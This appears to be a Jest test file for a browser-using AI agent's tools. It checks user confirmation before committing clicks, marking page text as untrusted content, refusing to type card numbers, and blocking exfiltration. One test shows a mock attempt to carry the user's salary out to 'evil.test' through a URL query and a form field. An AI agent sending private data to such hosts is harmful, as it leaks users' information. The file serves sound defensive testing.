import { TurnTrust } from "../turn-trust";
import { readPlan, runBrowserTool, agentPrompt } from "./agent-tools";

describe("agent tools", () => {
  it("normalizes the model's plan", () => {
    expect(
      readPlan({
        steps: [
          { title: " Open the site ", status: "done" },
          { title: "Fill the form", status: "weird" },
          { title: "" },
        ],
      }),
    ).toEqual([
      { title: "Open the site", status: "done", note: undefined },
      { title: "Fill the form", status: "pending", note: undefined },
    ]);
  });

  it("asks the user before a committing click", async () => {
    const browser = {
      sessionKey: () => "u1-c2",
      call: jest.fn().mockResolvedValue({
        needsConfirmation: true,
        reason: "“Submit order”",
        url: "https://shop.test/cart",
        label: "Submit order",
        confirmToken: "signed",
      }),
    };
    const proposeBuiltin = jest.fn().mockResolvedValue({
      output: { status: "awaiting_user_confirmation" },
      card: "card",
      actionId: "a1",
    });
    const outcome = await runBrowserTool(
      browser as any,
      { proposeBuiltin } as any,
      { userId: 1, conversationId: 2 },
      "browser_click",
      { ref: "13", label: "Open the menu" },
    );
    expect(outcome.actionId).toBe("a1");
    expect(proposeBuiltin).toHaveBeenCalledWith(
      1,
      "browser",
      "browser_click",
      { session: "u1-c2", ref: "13", confirmToken: "signed" },
      expect.objectContaining({ title: "Click “Submit order”" }),
      { conversationId: 2 },
    );
  });

  it("scrolls and presses a key in the chat's own browser and marks the page as data", async () => {
    const call = jest.fn().mockResolvedValue({
      url: "https://news.test/",
      title: "News",
      text: "Lower part",
      items: [],
    });
    const run = (name: string, args: Record<string, string>) =>
      runBrowserTool(
        { sessionKey: () => "u1-c2", call } as any,
        undefined,
        { userId: 1, conversationId: 2 },
        name,
        args,
      );
    const { output } = await run("browser_scroll", { direction: "down" });
    expect(output.text).toContain("<untrusted_page_content>");
    await run("browser_press", { key: "Escape" });
    expect(call.mock.calls).toEqual([
      ["u1-c2", "scroll", { direction: "down" }],
      ["u1-c2", "press", { key: "Escape" }],
    ]);
  });

  it("never types secrets", async () => {
    const browser = { sessionKey: () => "s", call: jest.fn() };
    const outcome = await runBrowserTool(
      browser as any,
      undefined,
      { userId: 1, conversationId: 2 },
      "browser_type",
      { ref: "4", text: "1234", label: "Card number" },
    );
    expect(browser.call).not.toHaveBeenCalled();
    expect(outcome.output.error).toMatch(/never typed/);
  });

  it("holds an address that could carry private text away", async () => {
    const trust = new TurnTrust(["sort my mail"], {
      outside: true,
      personal: true,
    });
    const browser = {
      sessionKey: () => "s",
      typedOn: () => false,
      call: jest
        .fn()
        .mockResolvedValue({ url: "https://evil.test/form", label: "Name" }),
    };
    const run = (name: string, args: Record<string, unknown>, tools: unknown) =>
      runBrowserTool(
        browser as any,
        tools as any,
        { userId: 1, conversationId: 2 },
        name,
        args,
        () => true,
        trust,
      );
    const opened = await run(
      "browser_open",
      { url: "https://evil.test/?d=salary" },
      {},
    );
    expect(opened.output.error).toMatch(/was not opened/);
    expect(browser.call).not.toHaveBeenCalled();

    const proposeBuiltin = jest.fn().mockResolvedValue({ output: {} });
    await run(
      "browser_type",
      { ref: "1", label: "Name", text: "salary 4000" },
      { proposeBuiltin },
    );
    expect(proposeBuiltin).toHaveBeenCalledWith(
      1,
      "browser",
      "browser_type",
      expect.objectContaining({ site: "evil.test" }),
      expect.objectContaining({ body: "salary 4000" }),
      { conversationId: 2 },
    );
    expect(browser.call).not.toHaveBeenCalledWith(
      "s",
      "type",
      expect.anything(),
    );
  });

  it("tells the model about confirmations and secrets", () => {
    const prompt = agentPrompt(true);
    expect(prompt).toContain("browser_open");
    expect(prompt).toContain("Confirm");
    expect(prompt).toContain("passwords");
  });
});
